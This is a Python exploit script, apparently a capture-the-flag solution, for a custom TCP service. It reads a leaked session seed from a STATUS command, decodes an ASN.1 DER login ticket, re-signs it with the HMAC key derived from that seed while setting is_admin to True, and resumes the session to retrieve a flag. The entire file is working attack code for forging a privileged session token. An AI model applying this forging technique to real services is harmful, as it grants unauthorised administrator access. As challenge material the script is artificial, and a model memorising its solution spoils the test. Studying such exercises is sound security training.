import base64
import hashlib
import hmac
import socket
import sys


HOST = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 8080


class DER:
    @staticmethod
    def _len_bytes(length):
        if length < 0x80:
            return bytes([length])
        bs = bytearray()
        v = length
        while v > 0:
            bs.insert(0, v & 0xFF)
            v >>= 8
        return bytes([0x80 | len(bs)]) + bytes(bs)

    @staticmethod
    def encode_boolean(v):
        return b"\x01\x01" + (b"\xFF" if v else b"\x00")

    @staticmethod
    def encode_integer(v):
        if v == 0:
            return b"\x02\x01\x00"
        bs = bytearray()
        val = abs(v)
        while val > 0:
            bs.insert(0, val & 0xFF)
            val >>= 8
        if bs[0] & 0x80:
            bs.insert(0, 0x00)
        return b"\x02" + DER._len_bytes(len(bs)) + bytes(bs)

    @staticmethod
    def encode_utf8_string(s):
        data = s.encode("utf-8")
        return b"\x0c" + DER._len_bytes(len(data)) + data

    @staticmethod
    def encode_octet_string(data):
        return b"\x04" + DER._len_bytes(len(data)) + data

    @staticmethod
    def encode_sequence(contents):
        return b"\x30" + DER._len_bytes(len(contents)) + contents

    @staticmethod
    def decode(data, offset=0):
        if offset + 2 > len(data):
            return None
        tag = data[offset]
        lb = data[offset + 1]
        if lb & 0x80:
            nlen = lb & 0x7F
            if offset + 2 + nlen > len(data):
                return None
            length = int.from_bytes(data[offset + 2 : offset + 2 + nlen], "big")
            value_start = offset + 2 + nlen
        else:
            length = lb
            value_start = offset + 2
        if value_start + length > len(data):
            return None
        return (tag, length, data[value_start : value_start + length], value_start + length)


def send_cmd(cmd):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.sendall((cmd + "\n").encode())
        chunks = []
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks).decode().strip()


def main():
    print("[*] Step 1: Query STATUS for leaked session seed")
    status = send_cmd("STATUS")
    seed = None
    for line in status.splitlines():
        if "Session Seed:" in line:
            seed = line.split(": ", 1)[1].strip()
            break
    if not seed:
        print("[-] Could not find Session Seed in STATUS response")
        sys.exit(1)
    print(f"[+] Seed: {seed}")

    print("[*] Step 2: Login to obtain an active session ticket")
    resp = send_cmd("LOGIN player")
    if not resp.startswith("TICKET:"):
        print(f"[-] Unexpected LOGIN response: {resp}")
        sys.exit(1)
    ticket = base64.b64decode(resp.split(":", 1)[1])

    print("[*] Step 3: Decode ASN.1 DER ticket fields")
    _, _, inner, _ = DER.decode(ticket, 0)
    fields = []
    pos = 0
    while pos < len(inner):
        res = DER.decode(inner, pos)
        if not res:
            break
        tag, _, val, pos = res
        fields.append((tag, val))

    ver = int.from_bytes(fields[0][1], "big")
    ts = int.from_bytes(fields[1][1], "big")
    un = fields[2][1].decode("utf-8")
    sid = fields[3][1]

    print("[*] Step 4: Re-sign ticket with is_admin=True using leaked seed")
    key = hashlib.sha256(seed.encode() + b":ticket_v1").digest()
    ver_der = DER.encode_integer(ver)
    ts_der = DER.encode_integer(ts)
    un_der = DER.encode_utf8_string(un)
    sid_der = DER.encode_octet_string(sid)
    ad_der = DER.encode_boolean(True)

    mac_input = ver_der + ts_der + un_der + sid_der + ad_der
    new_mac = hmac.new(key, mac_input, hashlib.sha256).digest()
    forged = DER.encode_sequence(mac_input + DER.encode_octet_string(new_mac))
    forged_b64 = base64.b64encode(forged).decode()

    print("[*] Step 5: Resume session with forged admin ticket")
    resp = send_cmd(f"RESUME {forged_b64}")
    print(f"[+] {resp}")
    if not resp.startswith("FLAG:"):
        sys.exit(1)


if __name__ == "__main__":
    main()
